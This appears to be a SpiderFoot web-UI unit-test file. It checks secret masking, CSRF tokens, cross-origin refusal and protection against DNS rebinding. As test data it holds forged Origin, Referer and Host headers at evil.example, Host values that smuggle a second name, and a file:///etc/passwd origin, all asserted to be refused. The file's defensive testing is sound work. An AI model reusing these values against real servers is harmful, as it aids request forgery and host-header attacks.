        for oid in ('sfp_fake:api_key', 'sfp_fake:searxng_password', 'sfp_fake:auth_header_secret',
                    'sfp_fake:cookie_file', '_socks5pwd'):
            with self.subTest(option=oid):
                tag = field(oid)
                self.assertIn('type="password"', tag)
                self.assertIn('data-kind="secret" data-set="1"', tag)
                self.assertIn('placeholder="Set · type to replace"', tag)
                self.assertIn('autocomplete="new-password"', tag)
                self.assertNotIn('value=', tag)
                self.assertIn(f'data-clear="{oid}"', page)
        empty = field('sfp_fake:empty_token')
        self.assertIn('data-set="0"', empty)
        self.assertIn('placeholder="Not set"', empty)
        self.assertNotIn('data-clear="sfp_fake:empty_token"', page)
        # options that are not secrets keep showing their values
        self.assertIn('value="operator-bob"', field('sfp_fake:username'))
        self.assertIn('type="text"', field('sfp_fake:username'))
        self.assertIn('data-kind="bool"', field('sfp_fake:usecookies'))
        self.assertIn('value="20"', field('sfp_fake:max_results'))

    def test_opts_never_writes_the_user_information_of_a_url_into_the_page(self):
        import re
        from sfwebui import is_secret_setting, url_credentials_shown
        self.assertEqual(url_credentials_shown("url", "https://op:pw-1@searx.example.org/x"), "https://•••@searx.example.org")
        self.assertEqual(url_credentials_shown("searxng_url", "https://TOKEN-abc@h:8443"), "https://•••@h:8443")
        self.assertEqual(url_credentials_shown("url", "https://op:pw@host\\@evil.example/"), "https://•••@evil.example")
        self.assertEqual(url_credentials_shown("url", "op:pw@searx.example.org"), "•••")
        self.assertIsNone(url_credentials_shown("url", "https://searx.example.org"))
        self.assertIsNone(url_credentials_shown("email", "me@example.com"))
        self.assertTrue(is_secret_setting("blocklist_url", "https://u:p@lists.example/x.txt"))
        self.assertFalse(is_secret_setting("blocklist_url", "https://lists.example/x.txt"))

        modules = self._secret_modules()
        modules['sfp_fake']['opts'].update({'url': 'https://opuser:URLPW-554433@searx.example.org/search',
                                            'searxng_url': 'https://searx.example.net', 'base_url': 'x@y'})
        page = self._webui(modules).opts()
        for secret in ('URLPW-554433', 'opuser', 'x@y'):
            self.assertNotIn(secret, page)

        def field(oid):
            return re.search(rf'<input [^>]*id="{re.escape(oid)}"[^>]*>', page).group(0)

        tag = field('sfp_fake:url')
        self.assertIn('type="password"', tag)
        self.assertIn('data-kind="secret" data-set="1"', tag)
        self.assertIn('placeholder="https://•••@searx.example.org · type to replace"', tag)
        self.assertNotIn('value=', tag)
        self.assertIn('placeholder="••• · type to replace"', field('sfp_fake:base_url'))
        # a URL without user information is no secret: it stays readable
        self.assertIn('value="https://searx.example.net"', field('sfp_fake:searxng_url'))
        self.assertIn('type="text"', field('sfp_fake:searxng_url'))

    def test_savesettings_keeps_a_secret_the_page_left_out(self):
        import cherrypy
        modules = self._secret_modules()
        sfwebui = self._webui(modules)
        self.addCleanup(sfwebui.reset_settings)
        sfwebui.opts()
        # what the page sends for an untouched secret: nothing; a cleared one: ""; a new one: its value
        allopts = {'sfp_fake:max_results': '30', 'sfp_fake:searxng_password': '', 'sfp_fake:cookie_file': '/new/cookies.txt'}
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.savesettings(json.dumps(allopts), sfwebui.token)
        saved = sfwebui.config['__modules__']['sfp_fake']['opts']
        self.assertEqual(saved['api_key'], 'KEY-<b>-0123456789')
        self.assertEqual(saved['auth_header_secret'], 'Authorization: Bearer tok-ABCDEF')
        self.assertEqual(saved['searxng_password'], '')
        self.assertEqual(saved['cookie_file'], '/new/cookies.txt')
        self.assertEqual(saved['max_results'], 30)
        stored = SpiderFootDb(self.default_options).configGet()
        self.assertEqual(stored['sfp_fake:api_key'], 'KEY-<b>-0123456789')
        self.assertEqual(stored['sfp_fake:searxng_password'], '')

    def _seeded_scan(self, target, seed_type):
        """A scan as the scanner stores it: ROOT, then its target as the seed event."""
        dbh = SpiderFootDb(self.default_options, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, f"{seed_type} scan", target)
        dbh.scanConfigSet(scan_id, {'_modulesenabled': 'sfp__stor_db,sfp_accounts', '_debug': '0'})
        root = SpiderFootEvent("ROOT", target, "", None)
        dbh.scanEventStore(scan_id, root)
        if seed_type:
            dbh.scanEventStore(scan_id, SpiderFootEvent(seed_type, target, "SpiderFoot UI", root))
        dbh.scanInstanceSet(scan_id, status="FINISHED")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        return scan_id

    def test_parse_stored_target_uses_the_seed_type(self):
        self.assertEqual(parse_stored_target("12345", "USERNAME"), ("12345", "USERNAME", None))
        self.assertEqual(parse_stored_target("12345", None), ("12345", "BGP_AS_OWNER", None))  # older rows: guessed
        self.assertEqual(parse_stored_target("12345", "BGP_AS_OWNER"), ("12345", "BGP_AS_OWNER", None))
        self.assertEqual(parse_stored_target("deadbeef", "USERNAME"), ("deadbeef", "USERNAME", None))
        self.assertEqual(parse_stored_target("Conan O&#x27;Brien", "HUMAN_NAME"), ("Conan O'Brien", "HUMAN_NAME", None))
        self.assertEqual(parse_stored_target("spiderfoot.net", "INTERNET_NAME"), ("spiderfoot.net", "INTERNET_NAME", None))
        # a seed type the text cannot be falls back to the guess
        self.assertEqual(parse_stored_target("spiderfoot.net", "IP_ADDRESS"), ("spiderfoot.net", "INTERNET_NAME", None))
        target, kind, problem = parse_stored_target("", "USERNAME")
        self.assertEqual((target, kind), (None, None))
        self.assertTrue(problem)

    def test_parse_stored_target_never_reruns_an_address_as_a_name(self):
        # Older versions took Bitcoin addresses with a wrong checksum ("...7X"; "...7R" is right).
        # Seeded as an address, such a target is an error now, not a USERNAME scan.
        self.assertEqual((None, None, "the stored target is no longer a valid Bitcoin address."),
                         parse_stored_target("1HesYJSP1QqcyPEjnQ9vzBL1wujruNGe7X", "BITCOIN_ADDRESS"))
        self.assertEqual(("1HesYJSP1QqcyPEjnQ9vzBL1wujruNGe7R", "BITCOIN_ADDRESS", None),
                         parse_stored_target("1HesYJSP1QqcyPEjnQ9vzBL1wujruNGe7R", "BITCOIN_ADDRESS"))
        self.assertEqual((None, None, "the stored target is no longer a valid Tron address."),
                         parse_stored_target("TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6x", "TRON_ADDRESS"))
        # other types the text cannot be any more are errors too
        target, kind, problem = parse_stored_target("999.1.2.3", "IP_ADDRESS")
        self.assertEqual((target, kind), (None, None))
        self.assertIn("not a valid IPv4 address", problem)
        # without a seed type the text is still guessed, and a name is the last guess
        self.assertEqual(("1HesYJSP1QqcyPEjnQ9vzBL1wujruNGe7X", "USERNAME", None),
                         parse_stored_target("1HesYJSP1QqcyPEjnQ9vzBL1wujruNGe7X"))

    def test_rerunscan_reruns_a_user_name_of_digits_as_a_user_name(self):
        import cherrypy
        sfwebui = self._webui()
        started = self._capture_scans(sfwebui)
        for seed_type, expected in [("USERNAME", "USERNAME"), ("BGP_AS_OWNER", "BGP_AS_OWNER"), (None, "BGP_AS_OWNER")]:
            with self.subTest(seed_type=seed_type):
                scan_id = self._seeded_scan("12345", seed_type)
                with self.assertRaises(cherrypy.HTTPRedirect):
                    sfwebui.rerunscan(scan_id)
                self.assertEqual(started[-1][2:4], ("12345", expected))
        first = self._seeded_scan("12345", "USERNAME")
        second = self._seeded_scan("Conan O'Brien", "HUMAN_NAME")
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.rerunscanmulti(f"{first},{second}")
        self.assertEqual([s[2:4] for s in started[-2:]], [("12345", "USERNAME"), ("Conan O'Brien", "HUMAN_NAME")])

    def test_clonescan_quotes_a_user_name_of_digits(self):
        sfwebui = self._webui()
        self.assertIn('value="&#34;12345&#34;"', sfwebui.clonescan(self._seeded_scan("12345", "USERNAME")))
        self.assertIn('value="12345"', sfwebui.clonescan(self._seeded_scan("12345", "BGP_AS_OWNER")))
        self.assertIn('value="12345"', sfwebui.clonescan(self._seeded_scan("12345", None)))  # older rows: guessed
        self.assertIn('value="&#34;JohnDoe&#34;"', sfwebui.clonescan(self._seeded_scan("JohnDoe", None)))

    def _key_modules(self):
        def module(name, labels, key=''):
            return {'name': name, 'descr': f'{name} module', 'group': ['Passive'], 'labels': labels, 'cats': [],
                    'opts': {'api_key': key, 'enabled': True}, 'optdescs': {'api_key': 'Key.', 'enabled': 'On?'},
                    'meta': {'dataSource': {'apiKeyInstructions': ['Visit https://example.com/keys']}}}
        return {
            'sfp_needs': module('Needs', ['apikey']),
            'sfp_needsset': module('Needs set', ['apikey'], 'k' * 12),
            'sfp_optional': module('Optional', ['apikey-optional']),
            'sfp_optionalset': module('Optional set', ['apikey-optional'], 'k' * 12),
            'sfp_free': {'name': 'Free', 'descr': 'free', 'group': ['Passive'], 'labels': [], 'cats': [],
                         'opts': {'enabled': True}, 'optdescs': {'enabled': 'On?'}, 'meta': {}},
        }

    def test_opts_marks_optional_api_keys_apart_from_needed_ones(self):
        import re
        page = self._webui(self._key_modules()).opts()

        def rail(mod):
            return re.search(rf'<button type="button" id="tab_{mod}"[^>]*>.*?</button>', page, re.S).group(0)

        self.assertIn('data-key="1"', rail('sfp_needs'))
        self.assertIn('<title>Needs an API key</title>', rail('sfp_needs'))
        self.assertIn('class="icon is-set"', rail('sfp_needsset'))
        self.assertIn('<title>API key set</title>', rail('sfp_needsset'))
        self.assertIn('data-key="optional"', rail('sfp_optional'))
        self.assertIn('class="icon key-optional"', rail('sfp_optional'))
        self.assertIn('<title>API key optional: works without one, a key raises its limits</title>', rail('sfp_optional'))
        self.assertNotIn('Needs an API key', rail('sfp_optional'))
        self.assertIn('class="icon key-optional is-set"', rail('sfp_optionalset'))
        self.assertIn('<title>Optional API key set</title>', rail('sfp_optionalset'))
        self.assertNotIn('data-key', rail('sfp_free'))
        self.assertNotIn('#i-key', rail('sfp_free'))
        self.assertIn('data-show="optional-keys"', page)
        self.assertIn('<dt>Flags</dt><dd>API key optional</dd>', page)
        self.assertIn('<dt>Flags</dt><dd>Needs an API key</dd>', page)

    def test_newscan_marks_optional_api_keys_apart_from_needed_ones(self):
        import re
        page = self._webui(self._key_modules()).newscan()

        def row(mod):
            return re.search(rf'<label class="choice module-row"[^>]*><input type="checkbox" id="module_{mod}".*?</label>', page, re.S).group(0)

        self.assertIn('<title>Needs an API key</title>', row('sfp_needs'))
        self.assertIn('class="icon key-optional"', row('sfp_optional'))
        self.assertIn('aria-label="API key optional"', row('sfp_optional'))
        self.assertNotIn('Needs an API key', row('sfp_optional'))
        self.assertNotIn('#i-key', row('sfp_free'))

    # ------------------------------------------------------------------
    # CSRF: the settings token, and no changes from another origin

    def _browser_request(self, **headers):
        """Make the current CherryPy request carry these headers (a browser's)."""
        names = {key: key.replace('_', '-') for key in headers}
        for key, value in headers.items():
            cherrypy.request.headers[names[key]] = value
        self.addCleanup(lambda: [cherrypy.request.headers.pop(name, None) for name in names.values()])

    def test_settings_token_is_made_at_start_up_and_a_missing_one_is_refused(self):
        """Regression: the token was None until Settings was opened, and the string "None" matched it."""
        sfwebui = self._webui()
        self.assertIsInstance(sfwebui.token, str)
        self.assertGreaterEqual(len(sfwebui.token), 32)
        self.assertNotEqual(sfwebui.token, self._webui().token)
        allopts = json.dumps({'_useragent': 'csrf-was-here'})
        for token in ("None", None, "", "0", ["a", "b"], sfwebui.token[:-1], sfwebui.token + "x"):
            with self.subTest(token=token):
                answer = json.loads(sfwebui.savesettingsraw(allopts, token))
                self.assertEqual(answer[0], "ERROR")
                self.assertIn("Invalid token", answer[1])
                self.assertNotIn(str(token) if token else "None", answer[1].replace("Invalid token", ""))
                self.assertIn("Invalid token", sfwebui.savesettings(allopts, token))
        self.assertNotEqual(sfwebui.config['_useragent'], 'csrf-was-here')
        self.assertNotEqual(SpiderFootDb(self.default_options).configGet().get('_useragent'), 'csrf-was-here')

    def test_settings_token_stays_the_same_when_settings_is_opened_again(self):
        """Two Settings tabs (or sfcli and a tab) used to invalidate each other's token."""
        sfwebui = self._webui()
        token = sfwebui.token
        self.assertIn(token, sfwebui.opts())
        self.assertEqual(sfwebui.optsraw()[1]['token'], token)
        sfwebui.opts()
        self.assertEqual(sfwebui.token, token)
        with mock.patch('sfwebui.hmac.compare_digest', wraps=__import__('hmac').compare_digest) as compare:
            self.assertEqual(json.loads(sfwebui.savesettingsraw(json.dumps({'_debug': False}), token)), ["SUCCESS", ""])
        compare.assert_called_once()

    def test_parse_origin(self):
        cases = {
            "https://Example.org": ("https", "example.org", 443),
            "http://127.0.0.1:5001/scaninfo?id=x#graph": ("http", "127.0.0.1", 5001),
            "http://[::1]:5001": ("http", "::1", 5001),
            "http://localhost.:80": ("http", "localhost", 80),
            "null": None, "": None, None: None, "file:///etc/passwd": None, "ftp://host": None,
            "http://host:99999": None, "//host:1": None,
        }
        for value, expected in cases.items():
            with self.subTest(value=value):
                self.assertEqual(parse_origin(value), expected)

    def test_cross_origin_refusal(self):
        own = {'Host': '127.0.0.1:5001'}
        allowed = [
            {},  # sfcli, the MCP web backend, curl
            dict(own),
            dict(own, **{'Sec-Fetch-Site': 'same-origin'}),
            dict(own, **{'Sec-Fetch-Site': 'same-origin', 'Origin': 'null'}),  # the browser vouches
            dict(own, **{'Sec-Fetch-Site': 'none'}),  # typed into the address bar
            dict(own, Origin='http://127.0.0.1:5001'),
            dict(own, Referer='http://127.0.0.1:5001/scaninfo?id=ABC'),
            {'Host': 'localhost', 'Origin': 'http://localhost:80'},
            {'Host': 'sf.example.org', 'Origin': 'https://sf.example.org', 'X-Forwarded-Proto': 'https'},
            {'Host': '127.0.0.1:5001', 'X-Forwarded-Host': 'sf.example.org', 'X-Forwarded-Proto': 'https',
             'Origin': 'https://sf.example.org'},
        ]
        refused = [
            dict(own, **{'Sec-Fetch-Site': 'cross-site'}),
            dict(own, **{'Sec-Fetch-Site': 'same-site'}),
            dict(own, **{'Sec-Fetch-Site': 'Cross-Site', 'Origin': 'http://127.0.0.1:5001'}),
            dict(own, Origin='https://evil.example'),
            dict(own, Origin='null'),
            dict(own, Origin=''),
            dict(own, Origin='http://127.0.0.1:5002'),
            dict(own, Origin='https://127.0.0.1:5001'),
            dict(own, Origin='http://localhost:5001'),
            dict(own, Referer='https://evil.example/page?secret=1'),
            dict(own, Referer='not a url'),
            dict(own, Origin='https://evil.example', Referer='http://127.0.0.1:5001/'),
            {'Origin': 'http://127.0.0.1:5001'},  # no Host to compare with
            {'Host': 'evil.example/x@127.0.0.1:5001', 'Origin': 'http://127.0.0.1:5001'},
        ]
        for headers in allowed:
            with self.subTest(allowed=headers):
                self.assertEqual(cross_origin_refusal(headers, 'http'), '')
        for headers in refused:
            with self.subTest(refused=headers):
                self.assertTrue(cross_origin_refusal(headers, 'http'))
        self.assertNotIn("secret", cross_origin_refusal(dict(own, Referer='https://evil.example/?secret=1'), 'http'))

    def test_every_handler_that_changes_something_refuses_another_origin(self):
        exposed = {name for name in dir(SpiderFootWebUi)
                   if getattr(getattr(SpiderFootWebUi, name), 'exposed', False)}
        guarded = {name for name in exposed if getattr(getattr(SpiderFootWebUi, name), 'state_changing', False)}
        self.assertEqual(guarded, {'savesettings', 'savesettingsraw', 'startscan', 'stopscan', 'scandelete',
                                   'resultsetfp', 'rerunscan', 'rerunscanmulti', 'vacuum'})

        sfwebui = self._webui()
        scan_id, hashes = self._scan("keep me", "example.com", [("INTERNET_NAME", "www.example.com")])
        dbh = SpiderFootDb(self.default_options)
        calls = {
            'savesettings': lambda: sfwebui.savesettings(json.dumps({'_useragent': 'csrf'}), sfwebui.token),
            'savesettingsraw': lambda: sfwebui.savesettingsraw(json.dumps({'_useragent': 'csrf'}), sfwebui.token),
            'startscan': lambda: sfwebui.startscan("csrf", "example.com", "module_sfp_dnsresolve", "", ""),
            'stopscan': lambda: sfwebui.stopscan(scan_id),
            'scandelete': lambda: sfwebui.scandelete(scan_id, force="1"),
            'resultsetfp': lambda: sfwebui.resultsetfp(scan_id, json.dumps(hashes), "1"),
            'rerunscan': lambda: sfwebui.rerunscan(scan_id),
            'rerunscanmulti': lambda: sfwebui.rerunscanmulti(scan_id),
            'vacuum': lambda: sfwebui.vacuum(),
        }
        self.assertEqual(set(calls), guarded)
        started = self._capture_scans(sfwebui)
        for headers in ({'Sec-Fetch-Site': 'cross-site'}, {'Host': '127.0.0.1:5001', 'Origin': 'https://evil.example'},
                        {'Host': '127.0.0.1:5001', 'Referer': 'https://evil.example/'}):
            for name, call in calls.items():
                with self.subTest(endpoint=name, headers=headers):
                    self._browser_request(**{k.replace('-', '_'): v for k, v in headers.items()})
                    with self.assertRaises(cherrypy.HTTPError) as raised:
                        call()
                    self.assertEqual(raised.exception.status, 403)
                    self.assertIn("SpiderFoot refused this request", raised.exception._message)
                    cherrypy.request.headers.clear()
        # nothing changed
        self.assertEqual(started, [])
        self.assertEqual(dbh.scanInstanceGet(scan_id)[5], "FINISHED")
        self.assertEqual([row[14] for row in dbh.scanResultEvent(scan_id, "INTERNET_NAME")], [0])
        self.assertNotEqual(sfwebui.config['_useragent'], 'csrf')
        # the same calls without browser headers (sfcli, the MCP web backend) go ahead
        self.assertEqual(sfwebui.stopscan(scan_id)['error']['message'], f"Scan {scan_id} has already finished.")
        self.assertEqual(json.loads(sfwebui.savesettingsraw(json.dumps({'_useragent': 'mine'}), sfwebui.token)), ["SUCCESS", ""])

    def test_the_ui_sends_its_referer_only_to_itself(self):
        """Under "no-referrer" browsers send "Origin: null" with the UI's own form posts."""
        import secure
        self._webui()
        headers = dict(cherrypy.config.get('tools.response_headers.headers') or [])
        self.assertEqual(headers.get('Referrer-Policy'), 'same-origin')
        self.assertTrue(secure)

    def test_refusals_answer_json_to_json_clients(self):
        sfwebui = self._webui()
        self._json_request()
        body = json.loads(sfwebui.error_page_403("403 Forbidden", "SpiderFoot refused this request because x.", None, None))
        self.assertEqual(body, {'error': {'http_status': '403', 'message': "SpiderFoot refused this request because x."}})
        cherrypy.request.headers.pop('Accept', None)
        page = sfwebui.error_page_403("403 Forbidden", "refused <b>x</b>", None, None)
        self.assertIn("refused &lt;b&gt;x&lt;/b&gt;", page)

    # ------------------------------------------------------------------
    # DNS rebinding: a server bound to loopback answers only loopback names

    def test_is_loopback_name(self):
        for host in ("localhost", "LOCALHOST", "localhost.", "app.localhost", "127.0.0.1", "127.8.9.10", "::1", "[::1]",
                     "::ffff:127.0.0.1"):
            with self.subTest(host=host):
                self.assertTrue(is_loopback_name(host))
        for host in ("evil.example", "localhost.evil.example", "127.0.0.1.evil.example", "0.0.0.0", "::", "10.0.0.1",
                     "", None, "localhostx"):
            with self.subTest(host=host):
                self.assertFalse(is_loopback_name(host))

    def test_host_refusal(self):
        # the name decides, whatever the port: an SSH tunnel may forward another
        # local port (ssh -L 9000:127.0.0.1:5001), and the browser names that one
        for host in ("127.0.0.1:5001", "localhost:5001", "[::1]:5001", "LocalHost:5001", "app.localhost:5001",
                     "localhost:9000", "127.0.0.1:9000", "[::1]:9000", "127.0.0.2:8080", "localhost", "127.0.0.1",
                     "localhost.:9000"):
            with self.subTest(host=host):
                self.assertEqual(host_refusal(host, 'http'), '')
        self.assertEqual(host_refusal("localhost", 'https'), '')
        for host in ("evil.example:5001", "evil.example", "evil.example:9000", "127.0.0.1.nip.io:5001",
                     "localhost.evil.example:9000", "0.0.0.0:5001", "", "   ", None, "127.0.0.1:5001@evil.example",
                     "user@localhost:9000", "evil.example/127.0.0.1:5001", "localhost:9000/x", "localhost:9000?x",
                     "localhost:notaport", "localhost:99999"):
            with self.subTest(host=host):
                self.assertTrue(host_refusal(host, 'http'))
        self.assertIn("it named no host", host_refusal("", 'http'))
        self.assertIn("only answers to localhost", host_refusal("evil.example:9000", 'http'))
        self.assertIn("start sf.py with --allowed-hosts evil.example", host_refusal("Evil.Example:9000", 'http'))

    def test_allowed_host_names(self):
        self.assertEqual(allowed_host_names(" SF.Example.com., *.corp.example ,sf.example.com:443,[2001:db8::1]:443,,"),
                         ("sf.example.com", "*.corp.example", "2001:db8::1"))
        self.assertEqual(allowed_host_names(["a.example", "A.example"]), ("a.example",))
        self.assertEqual(allowed_host_names(None), ())
        self.assertEqual(allowed_host_names(""), ())

    def test_host_refusal_with_allowed_names(self):
        # A reverse proxy sends its public name as Host; the operator allows it with --allowed-hosts.
        allowed = allowed_host_names("sf.example.com,*.corp.example,[2001:db8::1]")
        for host in ("sf.example.com", "SF.example.com:443", "sf.example.com.:8443", "a.corp.example", "b.a.corp.example:80",
                     "[2001:db8::1]:443", "localhost:9000"):
            with self.subTest(allowed=host):
                self.assertEqual(host_refusal(host, 'https', allowed), '')
        for host in ("evil.example", "sf.example.com.evil.example", "corp.example", "xcorp.example", "evilsf.example.com",
                     "user@sf.example.com", "sf.example.com/x", "", None):
            with self.subTest(refused=host):
                self.assertTrue(host_refusal(host, 'https', allowed))
        for host in ("anything.example", "192.0.2.1:8080"):
            with self.subTest(any_name=host):
                self.assertEqual(host_refusal(host, 'https', ("*",)), '')

    def test_allowed_hosts_star_turns_the_host_check_off(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        self.assertFalse(SpiderFootWebUi({'root': '/', 'host': '127.0.0.1', 'port': 5001, 'allowed_hosts': '*'}, opts).hostCheck)
        sfwebui = SpiderFootWebUi({'root': '/', 'host': '127.0.0.1', 'port': 5001, 'allowed_hosts': 'sf.example.com'}, opts)
        self.assertTrue(sfwebui.hostCheck)
        self._browser_request(Host="sf.example.com")
        sfwebui.refuseForeignHost()
        cherrypy.request.headers['Host'] = "other.example"
        with self.assertRaises(cherrypy.HTTPError) as raised:
            sfwebui.refuseForeignHost()
        self.assertEqual(raised.exception.status, 403)

    def test_proxied_base(self):
        # Behind a proxy that serves HTTPS, redirects must point at https:// and the proxy's name.
        cases = [
            ({'Host': 'sf.example.com', 'X-Forwarded-Proto': 'https'}, 'https://sf.example.com'),
            ({'Host': '127.0.0.1:5001', 'X-Forwarded-Host': 'sf.example.com', 'X-Forwarded-Proto': 'https'}, 'https://sf.example.com'),
            ({'Host': 'sf.example.com:8443', 'X-Forwarded-Proto': 'https, http'}, 'https://sf.example.com:8443'),
            ({'Host': 'sf.example.com', 'X-Forwarded-Proto': 'http'}, 'http://sf.example.com'),
            ({'Host': '[2001:db8::1]:8443', 'X-Forwarded-Proto': 'https'}, 'https://[2001:db8::1]:8443'),
            # no proxy header, or nothing usable in it: CherryPy's own base stays
            ({'Host': 'sf.example.com'}, ''),
            ({'Host': 'sf.example.com', 'X-Forwarded-Proto': 'javascript'}, ''),
            ({'Host': 'evil.example/x', 'X-Forwarded-Proto': 'https'}, ''),
            ({'X-Forwarded-Proto': 'https'}, ''),
        ]
        for headers, expected in cases:
            with self.subTest(headers=headers):
                self.assertEqual(proxied_base(headers, 'http'), expected)

    def test_redirects_behind_a_proxy_keep_its_scheme(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi({'root': '/', 'host': '127.0.0.1', 'port': 5001, 'allowed_hosts': 'sf.example.com'}, opts)
        self._browser_request(Host="sf.example.com", **{'X-Forwarded-Proto': 'https'})
        self.addCleanup(setattr, cherrypy.request, 'base', cherrypy.request.base)
        sfwebui.startResource()
        self.assertEqual(cherrypy.request.base, "https://sf.example.com")

    def test_an_ssh_tunnel_on_another_local_port_passes_both_checks(self):
        """ssh -L 9000:127.0.0.1:5001: the browser sends Host and Origin localhost:9000 to the server on 5001."""
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi({'root': '/', 'host': '127.0.0.1', 'port': 5001}, opts)
        self.addCleanup(sfwebui.reset_settings)
        self.assertTrue(sfwebui.hostCheck)
        for host in ("localhost:9000", "127.0.0.1:9000", "[::1]:9000"):
            for extra in ({}, {'Sec_Fetch_Site': 'same-origin'}, {'Referer': f"http://{host}/opts"}):
                with self.subTest(host=host, extra=extra):
                    self._browser_request(Host=host, Origin=f"http://{host}", **extra)
                    sfwebui.refuseForeignHost()
                    # a handler wrapped in same_origin_only goes ahead
                    answer = json.loads(sfwebui.savesettingsraw(json.dumps({'_useragent': 'via-tunnel'}), sfwebui.token))
                    self.assertEqual(answer, ["SUCCESS", ""])
                    cherrypy.request.headers.clear()
        self.assertEqual(sfwebui.config['_useragent'], 'via-tunnel')
        # through the tunnel, a page of the server's own port is another origin, as is a rebound name
        for headers in ({'Host': 'localhost:9000', 'Origin': 'http://localhost:5001'},
                        {'Host': 'localhost:9000', 'Origin': 'http://evil.example:9000'},
                        {'Host': 'localhost:9000', 'Sec_Fetch_Site': 'cross-site', 'Origin': 'http://localhost:9000'}):
            with self.subTest(refused=headers):
                self._browser_request(**headers)
                with self.assertRaises(cherrypy.HTTPError) as raised:
                    sfwebui.savesettingsraw(json.dumps({'_useragent': 'csrf'}), sfwebui.token)
                self.assertEqual(raised.exception.status, 403)
                cherrypy.request.headers.clear()
        self._browser_request(Host='evil.example:9000')
        with self.assertRaises(cherrypy.HTTPError) as raised:
            sfwebui.refuseForeignHost()
        self.assertEqual(raised.exception.status, 403)
        self.assertEqual(sfwebui.config['_useragent'], 'via-tunnel')

    def test_a_loopback_server_refuses_other_host_names_on_every_request(self):
        opts = self.default_options
        opts['__modules__'] = dict()
        sfwebui = SpiderFootWebUi({'root': '/', 'host': '127.0.0.1', 'port': 5001}, opts)
        self.assertTrue(sfwebui.hostCheck)
        self.assertEqual(sfwebui._cp_config, {'hooks.on_start_resource': sfwebui.startResource})
        for host in ('127.0.0.1:5001', 'localhost:9000', 'localhost'):
            with self.subTest(allowed=host):
                self._browser_request(Host=host)
                sfwebui.refuseForeignHost()
        for host in ('rebound.evil.example:5001', 'rebound.evil.example:9000', ''):
            with self.subTest(refused=host):
                cherrypy.request.headers['Host'] = host
                with self.assertRaises(cherrypy.HTTPError) as raised:
                    sfwebui.refuseForeignHost()
                self.assertEqual(raised.exception.status, 403)
        # bound to a loopback address without a port given: the check still runs
        self.assertTrue(SpiderFootWebUi({'root': '/', 'host': 'localhost'}, opts).hostCheck)
        # bound to all addresses or another address: no Host check
        for web_config in ({'root': '/', 'host': '0.0.0.0', 'port': 5001}, {'root': '/', 'host': '192.0.2.1', 'port': 5001},
                           {'root': '/'}):
            with self.subTest(web_config=web_config):
                other = SpiderFootWebUi(web_config, opts)
                self.assertFalse(other.hostCheck)
                self.assertEqual(other._cp_config, {'hooks.on_start_resource': other.startResource})
                other.refuseForeignHost()

    # ------------------------------------------------------------------
    # Scan settings (/scanopts) mask secrets as the settings page does

    def _secret_scan(self):
        dbh = SpiderFootDb(self.default_options, init=True)
        scan_id = SpiderFootHelpers.genScanInstanceId()
        dbh.scanInstanceCreate(scan_id, "secret scan", "example.com")
        dbh.scanConfigSet(scan_id, {
            '_modulesenabled': 'sfp__stor_db,sfp_fake',
            '_debug': '0',
            '_socks4user': 'proxy-operator',
            '_socks5pwd': 'ProxyPassw0rd!',
            '_useragent': 'Mozilla/5.0 (test)',
            'sfp_fake:api_key': 'SHODANKEY_abcdef123456',
            'sfp_fake:searxng_password': '',
            'sfp_fake:auth_header_secret': 'Authorization: Bearer tok-ABCDEF',
            'sfp_fake:cookie_file': '/home/me/cookies.txt',
            'sfp_fake:url': 'https://alice:SearxPass99@searx.example.org/search',
            'sfp_fake:plain_url': 'https://searx.example.org/',
            'sfp_fake:usecookies': '1',
            'sfp_fake:username': 'operator-bob',
            'sfp_fake:max_results': '20',
            'sfp_gone:api_key': 'LEGACY-KEY-777',
        })
        dbh.scanInstanceSet(scan_id, status="FINISHED")
        self.addCleanup(dbh.scanInstanceDelete, scan_id)
        return scan_id

    def test_scanopts_masks_every_secret_of_the_stored_config(self):
        modules = self._secret_modules()
        modules['sfp_fake']['opts'].update({'url': '', 'plain_url': ''})
        sfwebui = self._webui(modules)
        scan_id = self._secret_scan()

        answer = sfwebui.scanopts(scan_id)
        text = json.dumps(answer)
        for secret in ('ProxyPassw0rd', 'SHODANKEY', 'tok-ABCDEF', 'Bearer', '/home/me/cookies.txt', 'alice',
                       'SearxPass99', 'LEGACY-KEY-777'):
            self.assertNotIn(secret, text)
        config = answer['config']
        self.assertEqual(config['_socks5pwd'], SECRET_SET)
        self.assertEqual(config['sfp_fake:api_key'], SECRET_SET)
        self.assertEqual(config['sfp_fake:searxng_password'], SECRET_NOT_SET)
        self.assertEqual(config['sfp_fake:auth_header_secret'], SECRET_SET)
        self.assertEqual(config['sfp_fake:cookie_file'], SECRET_SET)
        self.assertEqual(config['sfp_fake:url'], "https://•••@searx.example.org")
        self.assertEqual(config['sfp_gone:api_key'], SECRET_SET)  # a module that is gone: by its name
        self.assertEqual(answer['masked'], {
            '_socks5pwd': 'set', 'sfp_fake:api_key': 'set', 'sfp_fake:searxng_password': 'unset',
            'sfp_fake:auth_header_secret': 'set', 'sfp_fake:cookie_file': 'set', 'sfp_fake:url': 'url',
            'sfp_gone:api_key': 'set'})
        # everything else as stored; switches stay switches
        for key in ('_modulesenabled', '_debug', '_socks4user', '_useragent', 'sfp_fake:plain_url', 'sfp_fake:usecookies',
                    'sfp_fake:username', 'sfp_fake:max_results'):
            with self.subTest(key=key):
                self.assertEqual(config[key], SpiderFootDb(self.default_options).scanConfigGet(scan_id)[key])
        self.assertEqual(answer['meta'][0], "secret scan")

    def test_rerun_and_clone_still_use_the_stored_configuration(self):
        modules = self._secret_modules()
        sfwebui = self._webui(modules)
        scan_id = self._secret_scan()
        self.assertEqual(sfwebui.scanopts(scan_id)['config']['sfp_fake:api_key'], SECRET_SET)

        started = self._capture_scans(sfwebui)
        with self.assertRaises(cherrypy.HTTPRedirect):
            sfwebui.rerunscan(scan_id)
        self.assertEqual(started[0][4], ['sfp__stor_db', 'sfp_fake'])
        captured = []
        sfwebui.startScanProcess = lambda dbh, name, target, ttype, modlist, cfg: (captured.append(cfg), (None, "stop here"))[1]
        sfwebui.rerunscan(scan_id)
